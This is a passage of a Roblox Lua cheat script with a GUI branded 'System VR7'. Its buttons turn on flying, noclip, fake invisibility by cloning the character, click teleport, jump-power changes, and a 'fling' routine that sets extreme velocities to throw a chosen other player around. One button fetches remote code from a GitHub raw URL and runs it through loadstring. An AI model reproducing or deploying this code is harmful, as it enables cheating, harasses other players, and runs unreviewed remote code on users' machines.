                        Game.Players.LocalPlayer.Character:TranslateBy(Game.Players.LocalPlayer.Character.Humanoid.MoveDirection * JumpPowerValue * HeartbeatWaitResult * 10)
                    end
                end)
            end
        end
    end)
    JumpPowerButton.MouseButton1Click:Connect(function()
        pcall(function()
            local JumpPowerTextFiltered = JumpPowerInput.Text:gsub("%D", "")
            local JumpPowerValue = JumpPowerTextFiltered == "" and 50 or JumpPowerTextFiltered
            LocalPlayer.Character.Humanoid.JumpPower = tonumber(JumpPowerValue)
            SendNotify("System VR7", "\239\191\189\217\133 \216\170\216\173\216\175\217\138\216\171 \217\130\217\136\216\169 \216\167\217\132\217\130\217\129\216\178", 5)
        end)
    end)
    FlySpeedButton.MouseButton1Click:Connect(function()
        pcall(function()
            local WalkSpeedTextFiltered = FlySpeedInput.Text:gsub("%D", "")
            local WalkSpeedValue = WalkSpeedTextFiltered == "" and 50 or WalkSpeedTextFiltered
            SpeedMultiplier = tonumber(WalkSpeedValue)
            SendNotify("System VR7", "\239\191\189\217\133 \216\170\216\173\216\175\217\138\216\171 \216\179\216\177\216\185\216\169 \216\167\217\132\216\183\217\138\216\177\216\167\217\134", 5)
        end)
    end)
    local ClonedCharacter = nil
    local PlayerCharacter = nil
    local IsInvisible = nil
    local IsFlinging = nil
    InvisibleButton.MouseButton1Click:Connect(function()
        ChangeToggleColor(InvisibleButton)
        if InvisibleButton.Ticket_Asset.ImageColor3 ~= Color3.fromRGB(0, 255, 0) then
            pcall(function()
                if IsFlinging and (PlayerCharacter and ClonedCharacter) and (PlayerCharacter:FindFirstChild("HumanoidRootPart") and (ClonedCharacter:FindFirstChild("HumanoidRootPart") and (ClonedCharacter.Humanoid.Health > 0 and PlayerCharacter.Humanoid.Health))) then
                    Invisible()
                end
            end)
        else
            if not getgenv().EnabledBefore then
                getgenv().EnabledBefore = true
                local LocalPlayer = Game:GetService("Players").LocalPlayer
                PlayerCharacter = LocalPlayer.Character or LocalPlayer.CharacterAdded:Wait()
                IsInvisible = false
                PlayerCharacter.Archivable = true
                ClonedCharacter = PlayerCharacter:Clone()
                local PlatformPart = Instance.new("Part", Workspace)
                PlatformPart.Anchored = true
                PlatformPart.Size = Vector3.new(200, 1, 200)
                PlatformPart.CFrame = CFrame.new(0, - 500, 0)
                PlatformPart.CanCollide = true
                PlatformPart.Transparency = 1
                ClonedCharacter.Parent = Workspace
                ClonedCharacter.HumanoidRootPart.CFrame = PlatformPart.CFrame * CFrame.new(0, 5, 0)
                local TargetPlayer = PlayerCharacter
                local NextChildIterator, ChildTable, ChildIterator = pairs(TargetPlayer:GetChildren())
                while true do
                    local ChildInstance
                    ChildIterator, ChildInstance = NextChildIterator(ChildTable, ChildIterator)
                    if ChildIterator == nil then
                        break
                    end
                    if ChildInstance:IsA("LocalScript") then
                        local ClonedScript = ChildInstance:Clone()
                        ClonedScript.Disabled = true
                        ClonedScript.Parent = ClonedCharacter
                    end
                end
                local TargetContainer = ClonedCharacter
                local DescendantIterator, CurrentDescendantIterator, CurrentDescendantKey = pairs(TargetContainer:GetDescendants())
                while true do
                    local CurrentDescendant
                    CurrentDescendantKey, CurrentDescendant = DescendantIterator(CurrentDescendantIterator, CurrentDescendantKey)
                    if CurrentDescendantKey == nil then
                        break
                    end
                    if CurrentDescendant:IsA("BasePart") and CurrentDescendant.Name == "HumanoidRootPart" then
                        CurrentDescendant.Transparency = 1
                    elseif CurrentDescendant:IsA("BasePart") then
                        CurrentDescendant.Transparency = 0.5
                    end
                end
                IsFlinging = true
                local function WaitForRootPart()
                    Game.Players.LocalPlayer.Character:WaitForChild("HumanoidRootPart")
                    if ClonedCharacter and ClonedCharacter.Parent then
                        ClonedCharacter:Destroy()
                    end
                    if PlatformPart and PlatformPart.Parent then
                        PlatformPart:Destroy()
                    end
                    PlayerCharacter.Archivable = true
                    ClonedCharacter = PlayerCharacter:Clone()
                    PlatformPart = Instance.new("Part", Workspace)
                    PlatformPart.Anchored = true
                    PlatformPart.Size = Vector3.new(200, 1, 200)
                    PlatformPart.CFrame = CFrame.new(0, - 500, 0)
                    PlatformPart.CanCollide = true
                    PlatformPart.Transparency = 1
                    ClonedCharacter.Parent = Workspace
                    ClonedCharacter.HumanoidRootPart.CFrame = PlatformPart.CFrame * CFrame.new(0, 5, 0)
                    local CharacterModel = ClonedCharacter
                    local IteratorFunction, TableToIterate, CurrentKey = pairs(CharacterModel:GetChildren())
                    while true do
                        local CurrentValue
                        CurrentKey, CurrentValue = IteratorFunction(TableToIterate, CurrentKey)
                        if CurrentKey == nil then
                            break
                        end
                        if CurrentValue:IsA("LocalScript") then
                            local ClonedScript = CurrentValue:Clone()
                            ClonedScript.Disabled = true
                            ClonedScript.Parent = ClonedCharacter
                        end
                    end
                    local Descendants = ClonedCharacter
                    local IteratorFunction, DescendantsTable, CurrentIndex = pairs(Descendants:GetDescendants())
                    while true do
                        local CurrentInstance
                        CurrentIndex, CurrentInstance = IteratorFunction(DescendantsTable, CurrentIndex)
                        if CurrentIndex == nil then
                            break
                        end
                        if CurrentInstance:IsA("BasePart") then
                            if CurrentInstance.Name ~= "HumanoidRootPart" then
                                CurrentInstance.Transparency = 0.5
                            else
                                CurrentInstance.Transparency = 1
                            end
                        end
                    end
                    if ClonedCharacter:FindFirstChild("Humanoid") then
                        ClonedCharacter.Humanoid.Died:Connect(function()
                            if PlayerCharacter and PlayerCharacter:FindFirstChild("Humanoid") then
                                PlayerCharacter.Humanoid.Health = 0
                            end
                        end)
                    end
                    PseudoAnchor = ClonedCharacter:FindFirstChild("HumanoidRootPart")
                end
                function CharacterDied()
                    Game.Players.LocalPlayer.Character:WaitForChild("HumanoidRootPart")
                    IsFlinging = false
                    LocalPlayer.CharacterAdded:Wait()
                    PlayerCharacter = LocalPlayer.Character or LocalPlayer.CharacterAdded:Wait()
                    IsFlinging = true
                    IsInvisible = false
                    local Character = PlayerCharacter
                    Workspace.CurrentCamera.CameraSubject = Character:WaitForChild("Humanoid")
                    PlayerCharacter:WaitForChild("Humanoid").Died:Connect(function()
                        CharacterDied()
                        InvisibleButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                    end)
                    WaitForRootPart()
                end
                PlayerCharacter.Humanoid.Died:Connect(function()
                    ClonedCharacter:Destroy()
                end)
                ClonedCharacter.Humanoid.Died:Connect(function()
                    PlayerCharacter.Humanoid.Health = 0
                end)
                LocalPlayer.CharacterAppearanceLoaded:Connect(CharacterDied)
                local TargetRootPart = nil
                Game:GetService("RunService").RenderStepped:Connect(function()
                    if TargetRootPart ~= nil then
                        TargetRootPart.CFrame = PlatformPart.CFrame * CFrame.new(0, 5, 0)
                    end
                end)
                TargetRootPart = ClonedCharacter.HumanoidRootPart
                function Invisible()
                    if IsInvisible then
                        local OriginalCameraCFrame = Workspace.Camera.CFrame
                        local PlayerRootPartCFrame = ClonedCharacter.HumanoidRootPart.CFrame
                        ClonedCharacter.HumanoidRootPart.CFrame = PlayerCharacter.HumanoidRootPart.CFrame
                        PlayerCharacter.HumanoidRootPart.CFrame = PlayerRootPartCFrame
                        ClonedCharacter.Humanoid:UnequipTools()
                        LocalPlayer.Character = PlayerCharacter
                        Workspace.CurrentCamera.CameraSubject = PlayerCharacter.Humanoid
                        TargetRootPart = ClonedCharacter.HumanoidRootPart
                        local CharacterInstance = ClonedCharacter
                        local IteratorFunction, ChildTable, CurrentIndex = pairs(CharacterInstance:GetChildren())
                        while true do
                            local CurrentChild
                            CurrentIndex, CurrentChild = IteratorFunction(ChildTable, CurrentIndex)
                            if CurrentIndex == nil then
                                break
                            end
                            if CurrentChild:IsA("LocalScript") then
                                CurrentChild.Disabled = true
                            end
                        end
                        task.wait()
                        Workspace.Camera.CFrame = OriginalCameraCFrame
                        IsInvisible = false
                        InvisibleButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                    else
                        local OriginalCameraCFrame = Workspace.Camera.CFrame
                        local OriginalRootCFrame = PlayerCharacter.HumanoidRootPart.CFrame
                        PlayerCharacter.HumanoidRootPart.CFrame = PlatformPart.CFrame * CFrame.new(0, 5, 0)
                        task.wait(0.1)
                        ClonedCharacter.HumanoidRootPart.CFrame = OriginalRootCFrame
                        PlayerCharacter.Humanoid:UnequipTools()
                        LocalPlayer.Character = ClonedCharacter
                        Workspace.CurrentCamera.CameraSubject = ClonedCharacter.Humanoid
                        TargetRootPart = PlayerCharacter.HumanoidRootPart
                        local TargetPlayer = ClonedCharacter
                        local IteratorFunction, ChildTable, CurrentIndex = pairs(TargetPlayer:GetChildren())
                        while true do
                            local ScriptInstance
                            CurrentIndex, ScriptInstance = IteratorFunction(ChildTable, CurrentIndex)
                            if CurrentIndex == nil then
                                break
                            end
                            if ScriptInstance:IsA("LocalScript") then
                                ScriptInstance.Disabled = false
                            end
                        end
                        task.wait()
                        Workspace.Camera.CFrame = OriginalCameraCFrame
                        IsInvisible = true
                        InvisibleButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(0, 255, 0)
                    end
                end
                WaitForRootPart()
                PlayerCharacter:WaitForChild("Humanoid").Died:Connect(function()
                    CharacterDied()
                end)
            end
            pcall(function()
                if IsFlinging and (PlayerCharacter and ClonedCharacter) and (PlayerCharacter:FindFirstChild("HumanoidRootPart") and (ClonedCharacter:FindFirstChild("HumanoidRootPart") and (ClonedCharacter.Humanoid.Health > 0 and PlayerCharacter.Humanoid.Health))) then
                    Invisible()
                end
            end)
            SendNotify("System VR7", "\239\191\189\216\176\216\167 \217\133\216\170\216\170 \216\180\216\186\217\132 \216\167\217\132\216\167\216\174\216\170\217\129\216\167\216\161 \217\133\217\134 \216\172\216\175\217\138\216\175", 5)
        end
    end)
    ShiftLockButton.MouseButton1Click:Connect(function()
        ChangeToggleColor(ShiftLockButton)
        if ShiftLockButton.Ticket_Asset.ImageColor3 ~= Color3.fromRGB(0, 255, 0) then
            if Game.CoreGui:FindFirstChild("ShiftlockGui") then
                Game.CoreGui:FindFirstChild("ShiftlockGui").Enabled = false
                Game.CoreGui:FindFirstChild("ShiftlockGui").LockButton.BtnIcon.ImageColor3 = Color3.fromRGB(255, 255, 255)
                EndForceShiftLock()
            end
        else
            if Game.CoreGui:FindFirstChild("ShiftlockGui") then
                Game.CoreGui:FindFirstChild("ShiftlockGui").Enabled = true
                return
            end
            local ShiftlockGui = Instance.new("ScreenGui")
            local LockButton = Instance.new("ImageButton")
            local BtnIcon = Instance.new("ImageLabel")
            local UICorner = Instance.new("UICorner")
            Instance.new("UICorner")
            ShiftlockGui.Name = "ShiftlockGui"
            ShiftlockGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
            ShiftlockGui.ResetOnSpawn = false
            ShiftlockGui.DisplayOrder = 69
            ShiftlockGui.Parent = Game.CoreGui
            LockButton.Name = "LockButton"
            LockButton.Parent = ShiftlockGui
            LockButton.AnchorPoint = Vector2.new(0.5, 0.5)
            LockButton.BackgroundColor3 = Color3.fromRGB(0, 0, 255)
            LockButton.BackgroundTransparency = 1
            LockButton.BorderSizePixel = 0
            LockButton.Position = UDim2.new(0.785, 0, 0.865, 0)
            LockButton.Size = UDim2.new(0, 65, 0, 65)
            LockButton.ZIndex = 3
            LockButton.Image = ""
            LockButton.AutoButtonColor = true
            LockButton.Draggable = true
            UICorner.Parent = LockButton
            UICorner.CornerRadius = UDim.new(1, 0)
            BtnIcon.Name = "BtnIcon"
            BtnIcon.Parent = LockButton
            BtnIcon.BackgroundTransparency = 1
            BtnIcon.Position = UDim2.new(0.15, 0, 0.15, 0)
            BtnIcon.Size = UDim2.new(0.7, 0, 0.7, 0)
            BtnIcon.ZIndex = 3
            BtnIcon.Image = "rbxasset://textures/ui/mouseLock_off.png"
            BtnIcon.ImageColor3 = Color3.fromRGB(255, 255, 255)
            BtnIcon.ScaleType = Enum.ScaleType.Fit
            local function LocalScriptFunction()
                local LocalScript = Instance.new("LocalScript", LockButton)
                Game:GetService("UserInputService")
                local IsButtonToggled = false
                local ButtonInstance = LocalScript.Parent
                ButtonInstance.MouseButton1Click:Connect(function()
                    IsButtonToggled = not IsButtonToggled
                    if IsButtonToggled then
                        ButtonInstance.BtnIcon.ImageColor3 = Color3.fromRGB(0, 170, 255)
                        Spawn(function()
                            while true do
                                if not IsButtonToggled then
                                    return
                                end
                                for _ = 0.3, 0.7, 0.1 do
                                    if not IsButtonToggled then
                                        break
                                    end
                                    wait(0.1)
                                end
                                for _ = 0.7, 0.3, - 0.1 do
                                    if not IsButtonToggled then
                                        break
                                    end
                                    wait(0.1)
                                end
                            end
                        end)
                        ForceShiftLock()
                    else
                        ButtonInstance.BtnIcon.ImageColor3 = Color3.fromRGB(255, 255, 255)
                        EndForceShiftLock()
                    end
                end)
                local OriginalRotationType = nil
                local UserGameSettings = UserSettings():GetService("UserGameSettings")
                local RenderSteppedConnection = nil
                function ForceShiftLock()
                    local _, OriginalRotationType = pcall(function()
                        return UserGameSettings.RotationType
                    end)
                    OriginalRotationType = OriginalRotationType
                    RenderSteppedConnection = Game:GetService("RunService").RenderStepped:Connect(function()
                        pcall(function()
                            UserGameSettings.RotationType = Enum.RotationType.CameraRelative
                        end)
                    end)
                end
                function EndForceShiftLock()
                    if RenderSteppedConnection then
                        RenderSteppedConnection:Disconnect()
                        pcall(function()
                            UserGameSettings.RotationType = OriginalRotationType or Enum.RotationType.MovementRelative
                        end)
                    end
                end
            end
            Coroutine.Wrap(LocalScriptFunction)()
            SendNotify("System VR7", "\239\191\189\217\133\217\131\217\134\217\131 \216\179\216\173\216\168 \216\167\217\132\216\178\216\177 \217\132\216\167\217\138 \217\133\217\131\216\167\217\134 \216\170\216\177\217\138\216\175\217\135", 3)
        end
    end)
    RespawnButton.MouseButton1Click:Connect(function()
        local RootPosition = GetRoot(LocalPlayer).Position
        LocalPlayer.Character:BreakJoints()
        pcall(function()
            LocalPlayer.Character.Humanoid.Health = 0
        end)
        LocalPlayer.CharacterAdded:Wait()
        task.wait(GetPing() + 0.1)
        TeleportTO(RootPosition.X, RootPosition.Y, RootPosition.Z, "pos", "safe")
    end)
    TeleportToolButton.MouseButton1Click:Connect(function()
        pcall(function()
            if not (Game.Players.LocalPlayer.Character:FindFirstChild("Click Tp") or Game.Players.LocalPlayer.Backpack:FindFirstChild("Click Tp")) then
                Game.Players.LocalPlayer:GetMouse()
                local ClickTpTool = Instance.new("Tool")
                ClickTpTool.RequiresHandle = false
                ClickTpTool.Name = "Click Tp"
                ClickTpTool.Activated:Connect(function()
                    local PlayerMouse = PlayersService.LocalPlayer:GetMouse()
                    Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = CFrame.new(PlayerMouse.Hit.X, PlayerMouse.Hit.Y + 3, PlayerMouse.Hit.Z, select(4, Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame:Components()))
                    TeleportTO(Pos.X, Pos.Y, Pos.Z, "pos", nil)
                end)
                ClickTpTool.Parent = Game.Players.LocalPlayer.Backpack
            end
        end)
    end)
    getgenv().Checksub_Button.MouseButton1Click:Connect(function()
        Loadstring(Game:HttpGet("https://raw.githubusercontent.com/Hm5011/hussain/refs/heads/main/sub%20checker"))()
        local NotificationSound = Instance.new("Sound", Game.Workspace)
        NotificationSound.SoundId = "rbxassetid://3398620867"
        NotificationSound.Volume = 10
        NotificationSound.Ended:Connect(function()
            NotificationSound:Destroy()
        end)
        local SoundInstance = NotificationSound
        NotificationSound.Play(SoundInstance)
    end)
    NoclipButton.MouseButton1Click:Connect(function()
        ChangeToggleColor(NoclipButton)
        if NoclipButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
            local IteratorFunction, ChildIndex, ChildInstance = ipairs(GetRoot(LocalPlayer).Parent:GetChildren())
            local BasePartsList = {}
            while true do
                local CurrentChild
                ChildInstance, CurrentChild = IteratorFunction(ChildIndex, ChildInstance)
                if ChildInstance == nil then
                    break
                end
                if CurrentChild:IsA("BasePart") then
                    table.insert(BasePartsList, CurrentChild)
                end
            end
            repeat
                wait(0.1)
                pcall(function()
                    local IteratorFunction, Table, Index = ipairs(BasePartsList)
                    while true do
                        local Value
                        Index, Value = IteratorFunction(Table, Index)
                        if Index == nil then
                            break
                        end
                        if LocalPlayer.Character[Value.Name].CanCollide then
                            task.wait()
                            LocalPlayer.Character[Value.Name].CanCollide = false
                        end
                    end
                end)
            until NoclipButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(255, 0, 0)
            local IteratorFunction, ColorIndex, CurrentIndex = ipairs(BasePartsList)
            while true do
                local PartName
                CurrentIndex, PartName = IteratorFunction(ColorIndex, CurrentIndex)
                if CurrentIndex == nil then
                    break
                end
                if not LocalPlayer.Character[PartName.Name].CanCollide then
                    task.wait(0.01)
                    LocalPlayer.Character[PartName.Name].CanCollide = true
                end
            end
            Game.Players.LocalPlayer.Character.Humanoid:ChangeState("GettingUp")
        end
    end)
    SaveCheckpointButton.MouseButton1Click:Connect(function()
        SavedPosition = GetRoot(LocalPlayer).Position
        SendNotify("System VR7", "\239\191\189\217\133 \216\173\217\129\216\184 \216\167\217\132\216\180\217\138\217\131 \216\168\217\136\217\138\217\134\216\170", 5)
    end)
    ClearCheckpointButton.MouseButton1Click:Connect(function()
        SavedPosition = nil
        SendNotify("System VR7", "\239\191\189\217\133 \216\173\216\176\217\129 \216\167\217\132\216\180\217\138\217\131 \216\168\217\136\217\138\217\134\216\170", 5)
    end)
    local IsToggleEnabled = true
    local MovementInput = {
        ForwardMovement = 0,
        b = 0,
        LeftMovement = 0,
        r = 0
    }
    local FlyVelocitySettings = {
        ForwardMovement = 0,
        b = 0,
        LeftMovement = 0,
        r = 0
    }
    local KeyDownConnection = nil
    local KeyUpConnection = nil
    ToggleButton.MouseButton1Click:Connect(function()
        ChangeToggleColor(ToggleButton)
        if ToggleButton.Ticket_Asset.ImageColor3 ~= Color3.fromRGB(0, 255, 0) then
            IsToggleEnabled = false
            FlyPadButton.Visible = false
            KeyDownConnection:Disconnect()
            KeyUpConnection:Disconnect()
            StopAnim()
        else
            IsToggleEnabled = true
            if Game:GetService("UserInputService").TouchEnabled then
                FlyPadButton.Visible = true
            end
            local CharacterTorso = LocalPlayer.Character:FindFirstChild("UpperTorso") or LocalPlayer.Character:FindFirstChild("Torso")
            local WalkTime = 0
            local function CreateAntiFlingBodies()
                local BodyGyroInstance = Instance.new("BodyGyro", CharacterTorso)
                BodyGyroInstance.GyroProportionalGain = 90000
                BodyGyroInstance.MaxTorque = Vector3.new(9000000000, 9000000000, 9000000000)
                BodyGyroInstance.Cframe = CharacterTorso.CFrame
                local BodyVelocityInstance = Instance.new("BodyVelocity", CharacterTorso)
                BodyVelocityInstance.Velocity = Vector3.new(0, 0.1, 0)
                BodyVelocityInstance.MaxForce = Vector3.new(9000000000, 9000000000, 9000000000)
                PlayAnim(10714347256, 4, 0)
                while true do
                    task.wait()
                    LocalPlayer.Character.Humanoid.PlatformStand = true
                    if MovementInput.LeftMovement + MovementInput.r ~= 0 or MovementInput.ForwardMovement + MovementInput.b ~= 0 then
                        WalkTime = WalkTime + SpeedMultiplier * 0.1
                        if SpeedMultiplier < WalkTime then
                            WalkTime = SpeedMultiplier
                        end
                    elseif MovementInput.LeftMovement + MovementInput.r == 0 and (MovementInput.ForwardMovement + MovementInput.b == 0 and WalkTime ~= 0) then
                        WalkTime = WalkTime - SpeedMultiplier * 0.1
                        if WalkTime < 0 then
                            WalkTime = 0
                        end
                    end
                    if MovementInput.LeftMovement + MovementInput.r ~= 0 or MovementInput.ForwardMovement + MovementInput.b ~= 0 then
                        BodyVelocityInstance.Velocity = (Game.Workspace.CurrentCamera.CoordinateFrame.LookVector * (MovementInput.ForwardMovement + MovementInput.b) + (Game.Workspace.CurrentCamera.CoordinateFrame * CFrame.new(MovementInput.LeftMovement + MovementInput.r, (MovementInput.ForwardMovement + MovementInput.b) * 0.2, 0).Position - Game.Workspace.CurrentCamera.CoordinateFrame.Position)) * WalkTime
                        FlyVelocitySettings = {
                            ForwardMovement = MovementInput.ForwardMovement,
                            b = MovementInput.b,
                            LeftMovement = MovementInput.LeftMovement,
                            r = MovementInput.r
                        }
                    elseif MovementInput.LeftMovement + MovementInput.r ~= 0 or (MovementInput.ForwardMovement + MovementInput.b ~= 0 or WalkTime == 0) then
                        BodyVelocityInstance.Velocity = Vector3.new(0, 0.1, 0)
                    else
                        BodyVelocityInstance.Velocity = (Game.Workspace.CurrentCamera.CoordinateFrame.LookVector * (FlyVelocitySettings.ForwardMovement + FlyVelocitySettings.b) + (Game.Workspace.CurrentCamera.CoordinateFrame * CFrame.new(FlyVelocitySettings.LeftMovement + FlyVelocitySettings.r, (FlyVelocitySettings.ForwardMovement + FlyVelocitySettings.b) * 0.2, 0).Position - Game.Workspace.CurrentCamera.CoordinateFrame.Position)) * WalkTime
                    end
                    BodyGyroInstance.Cframe = Game.Workspace.CurrentCamera.CoordinateFrame * CFrame.Angles(- math.rad((MovementInput.ForwardMovement + MovementInput.b) * 50 * WalkTime / SpeedMultiplier), 0, 0)
                    if not IsToggleEnabled then
                        MovementInput = {
                            ForwardMovement = 0,
                            b = 0,
                            LeftMovement = 0,
                            r = 0
                        }
                        FlyVelocitySettings = {
                            ForwardMovement = 0,
                            b = 0,
                            LeftMovement = 0,
                            r = 0
                        }
                        WalkTime = 0
                        BodyGyroInstance:Destroy()
                        BodyVelocityInstance:Destroy()
                        LocalPlayer.Character.Humanoid.PlatformStand = false
                        return
                    end
                end
            end
            KeyDownConnection = PlayerMouse.KeyDown:Connect(function(KeyPressed)
                if KeyPressed:lower() ~= "w" then
                    if KeyPressed:lower() ~= "s" then
                        if KeyPressed:lower() ~= "a" then
                            if KeyPressed:lower() == "d" then
                                MovementInput.r = 1
                                PlayAnim(10147823318, 4.81, 0)
                            end
                        else
                            MovementInput.LeftMovement = - 1
                            PlayAnim(10147823318, 3.55, 0)
                        end
                    else
                        MovementInput.b = - 1
                        PlayAnim(10147823318, 4.11, 0)
                    end
                else
                    MovementInput.ForwardMovement = 1
                    if LocalPlayer.Character.Humanoid.RigType ~= Enum.HumanoidRigType.IsR15RigType then
                        PlayAnim(282574440, 4.65, 0)
                    else
                        PlayAnim(10714177846, 4.65, 0)
                    end
                end
            end)
            KeyUpConnection = PlayerMouse.KeyUp:Connect(function(KeyReleased)
                if KeyReleased:lower() ~= "w" then
                    if KeyReleased:lower() ~= "s" then
                        if KeyReleased:lower() ~= "a" then
                            if KeyReleased:lower() == "d" then
                                MovementInput.r = 0
                                PlayAnim(10714347256, 4, 0)
                            end
                        else
                            MovementInput.LeftMovement = 0
                            PlayAnim(10714347256, 4, 0)
                        end
                    else
                        MovementInput.b = 0
                        PlayAnim(10714347256, 4, 0)
                    end
                else
                    MovementInput.ForwardMovement = 0
                    PlayAnim(10714347256, 4, 0)
                end
            end)
            CreateAntiFlingBodies()
        end
    end)
    FlyAButton.MouseButton1Down:Connect(function()
        Keypress("0x41")
    end)
    FlyAButton.MouseButton1Up:Connect(function()
        Keyrelease("0x41")
    end)
    FlySButton.MouseButton1Down:Connect(function()
        Keypress("0x53")
    end)
    FlySButton.MouseButton1Up:Connect(function()
        Keyrelease("0x53")
    end)
    FlyDButton.MouseButton1Down:Connect(function()
        Keypress("0x44")
    end)
    FlyDButton.MouseButton1Up:Connect(function()
        Keyrelease("0x44")
    end)
    FlyWButton.MouseButton1Down:Connect(function()
        Keypress("0x57")
    end)
    FlyWButton.MouseButton1Up:Connect(function()
        Keyrelease("0x57")
    end)
    ClickTargetToolButton.MouseButton1Click:Connect(function()
        local IteratorFunction, IteratorState, BackpackItemIterator = ipairs(LocalPlayer.Backpack:GetChildren())
        while true do
            local BackpackItem
            BackpackItemIterator, BackpackItem = IteratorFunction(IteratorState, BackpackItemIterator)
            if BackpackItemIterator == nil then
                break
            end
            if BackpackItem.Name == "ClickTarget" then
                BackpackItem:Destroy()
            end
        end
        local CharacterPartIterator, CharacterParts, CharacterPartIndex = ipairs(LocalPlayer.Character:GetChildren())
        while true do
            local TargetPart
            CharacterPartIndex, TargetPart = CharacterPartIterator(CharacterParts, CharacterPartIndex)
            if CharacterPartIndex == nil then
                break
            end
            if TargetPart.Name == "ClickTarget" then
                TargetPart:Destroy()
            end
        end
        local ClickTool = Instance.new("Tool")
        ClickTool.Name = "ClickTarget"
        ClickTool.RequiresHandle = false
        ClickTool.TextureId = "rbxassetid://13769558274"
        ClickTool.ToolTip = "\239\191\189\216\174\216\170\216\167\216\177 \216\180\216\174\216\181"
        local function HandleClickActivation()
            GetRoot(LocalPlayer)
            local RaycastTarget = PlayerMouse.Target
            local TargetPlayer = nil
            if RaycastTarget and RaycastTarget.Parent then
                if RaycastTarget.Parent:IsA("Model") then
                    TargetPlayer = Game.Players:GetPlayerFromCharacter(RaycastTarget.Parent)
                elseif RaycastTarget.Parent:IsA("Accessory") then
                    TargetPlayer = Game.Players:GetPlayerFromCharacter(RaycastTarget.Parent.Parent)
                end
                if TargetPlayer then
                    UpdateTarget(TargetPlayer)
                end
            end
        end
        ClickTool.Activated:Connect(function()
            HandleClickActivation()
        end)
        ClickTool.Parent = LocalPlayer.Backpack
    end)
    FlingTargetButton.MouseButton1Click:Connect(function()
        if TargetPlayerName ~= nil then
            ChangeToggleColor(FlingTargetButton)
            ViewTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            FocusTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            TargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            HeadsitTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            StandTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            BackpackTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            TargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            if FlingTargetButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                Game:GetService("StarterGui"):SetCore("SendNotification", {
                    Title = "System VR7",
                    Text = "\239\191\189\216\176\216\167 \217\133\216\167\216\183\216\167\216\177 \216\167\217\132\216\167\216\185\216\168 \217\133\216\185\217\134\216\167\217\135\216\167 \216\167\217\132\217\133\216\167\216\168 \217\129\217\138\217\135 \216\173\217\133\216\167\217\138\216\169",
                    Duration = 3
                })
                if Game.Players.LocalPlayer.Character and (Game.Players.LocalPlayer.Character.Humanoid and Game.Players.LocalPlayer.Character.Humanoid.RootPart) then
                    if Game.Players.LocalPlayer.Character.Humanoid.RootPart.Velocity.Magnitude < 50 then
                        getgenv().OldPos = Game.Players.LocalPlayer.Character.Humanoid.RootPart.CFrame
                    end
                    if PlayersService[TargetPlayerName].Character.Head then
                        Workspace.CurrentCamera.CameraSubject = PlayersService[TargetPlayerName].Character.Head
                    elseif PlayersService[TargetPlayerName].Character:FindFirstChildOfClass("Accessory"):FindFirstChild("Handle") then
                        Workspace.CurrentCamera.CameraSubject = PlayersService[TargetPlayerName].Character:FindFirstChildOfClass("Accessory"):FindFirstChild("Handle")
                    else
                        Workspace.CurrentCamera.CameraSubject = PlayersService[TargetPlayerName].Character.Humanoid
                    end
                    if not PlayersService[TargetPlayerName].Character:FindFirstChildWhichIsA("BasePart") then
                        return
                    end
                    local function TeleportPlayer(RootPart, PositionOffset, RotationCFrame)
                        Game.Players.LocalPlayer.Character.Humanoid.RootPart.CFrame = CFrame.new(RootPart.Position) * PositionOffset * RotationCFrame
                        Game.Players.LocalPlayer.Character:SetPrimaryPartCFrame(CFrame.new(RootPart.Position) * PositionOffset * RotationCFrame)
                        Game.Players.LocalPlayer.Character.Humanoid.RootPart.Velocity = Vector3.new(90000000, 900000000, 90000000)
                        Game.Players.LocalPlayer.Character.Humanoid.RootPart.RotVelocity = Vector3.new(900000000, 900000000, 900000000)
                    end
                    local function ToggleAntiFling()
                        getgenv().FPDH = Workspace.FallenPartsDestroyHeight
                        Workspace.FallenPartsDestroyHeight = 0 / 0
                        local HeightIncrement = 0
                        repeat
                            task.wait()
                            pcall(function()
                                if Game.Players.LocalPlayer.Character.Humanoid.RootPart and PlayersService[TargetPlayerName].Character.Humanoid then
                                    if PlayersService[TargetPlayerName].Character.Humanoid.RootPart.Velocity.Magnitude >= 50 then
                                        local IteratorFunction, TableToIterate, CurrentIndex = ipairs({
                                            {
                                                Vector3.new(0, 1.5, PlayersService[TargetPlayerName].Character.Humanoid.WalkSpeed),
                                                math.rad(90)
                                            },
                                            {
                                                Vector3.new(0, - 1.5, - PlayersService[TargetPlayerName].Character.Humanoid.WalkSpeed),
                                                0
                                            },
                                            {
                                                Vector3.new(0, 1.5, PlayersService[TargetPlayerName].Character.Humanoid.WalkSpeed),
                                                math.rad(90)
                                            },
                                            {
                                                Vector3.new(0, 1.5, PlayersService[TargetPlayerName].Character.Humanoid.RootPart.Velocity.Magnitude / 1.25),
                                                math.rad(90)
                                            },
                                            {
                                                Vector3.new(0, - 1.5, - PlayersService[TargetPlayerName].Character.Humanoid.RootPart.Velocity.Magnitude / 1.25),
                                                0
                                            },
                                            {
                                                Vector3.new(0, 1.5, PlayersService[TargetPlayerName].Character.Humanoid.RootPart.Velocity.Magnitude / 1.25),
                                                math.rad(90)
                                            },
                                            {
                                                Vector3.new(0, - 1.5, 0),
                                                math.rad(90)
                                            },
                                            {
                                                Vector3.new(0, - 1.5, 0),
                                                0
                                            },
                                            {
                                                Vector3.new(0, - 1.5, 0),
                                                math.rad(- 90)
                                            },
                                            {
                                                Vector3.new(0, - 1.5, 0),
                                                0
                                            }
                                        })
                                        while true do
                                            local CurrentValue
                                            CurrentIndex, CurrentValue = IteratorFunction(TableToIterate, CurrentIndex)
                                            if CurrentIndex == nil then
                                                break
                                            end
